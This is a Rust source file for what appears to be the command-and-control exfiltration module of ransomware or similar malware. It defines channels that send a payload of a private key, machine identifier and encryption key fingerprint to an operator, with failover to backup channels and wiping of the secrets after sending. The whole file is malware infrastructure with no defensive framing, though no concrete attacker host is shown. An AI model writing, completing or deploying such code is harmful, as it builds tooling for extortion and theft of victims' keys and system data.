use std::path::PathBuf;
use zeroize::Zeroize;

#[derive(Clone, Copy, PartialEq, Eq, Hash)]
pub enum ChannelError {
    Connection,
    Timeout,
    RateLimited,
    InvalidConfig,
    Other,
}

pub trait Channel: Send + Sync {
    fn name(&self) -> &'static str;
    fn send(&self, payload: &ExfilPayload) -> Result<(), ChannelError>;
    fn validate(&self) -> Result<(), ChannelError>;
    fn destroy(&mut self) {}
}

pub struct ExfilPayload {
    pub private_key: String,
    pub machine_identifier: String,
    pub encryption_key_fingerprint: String,
}

impl ExfilPayload {
    /// Zero every sensitive field. Safe to call multiple times.
    pub fn destroy(&mut self) {
        self.private_key.zeroize();
        self.machine_identifier.zeroize();
        self.encryption_key_fingerprint.zeroize();
    }
}

impl Drop for ExfilPayload {
    fn drop(&mut self) {
        self.destroy();
    }
}

pub struct C2 {
    channels: Vec<Box<dyn Channel>>,
    fallback: Option<Box<dyn Channel>>,
}

impl C2 {
    pub fn new() -> Self {
        C2 { channels: Vec::new(), fallback: None }
    }

    pub fn with(mut self, channel: Box<dyn Channel>) -> Self {
        self.channels.push(channel);
        self
    }

    pub fn fallback(mut self, channel: Box<dyn Channel>) -> Self {
        self.fallback = Some(channel);
        self
    }

    pub fn send(&self, payload: &ExfilPayload) -> Option<()> {
        let mut connection_failures: u8 = 0;

        for ch in &self.channels {
            // Skip channels that are misconfigured — they'd fail the
            // same way every time and shouldn't count as "offline".
            if ch.validate().is_err() {
                continue;
            }

            match ch.send(payload) {
                Ok(()) => return Some(()),
                Err(ChannelError::Connection) => {
                    connection_failures += 1;
                    if connection_failures >= 2 {
                        return self.run_fallback(payload);
                    }
                }
                Err(_) => {}
            }
        }

        self.run_fallback(payload)
    }

    fn run_fallback(&self, payload: &ExfilPayload) -> Option<()> {
        // Fallback is validated too; if it's broken there's nothing to do.
        let fb = self.fallback.as_ref()?;
        if fb.validate().is_err() {
            return None;
        }
        fb.send(payload).ok()
    }

    pub fn destroy(&mut self) {
        for ch in &mut self.channels {
            ch.destroy();
        }
        if let Some(fb) = &mut self.fallback {
            fb.destroy();
        }
        self.channels.clear();
        self.fallback = None;
    }
}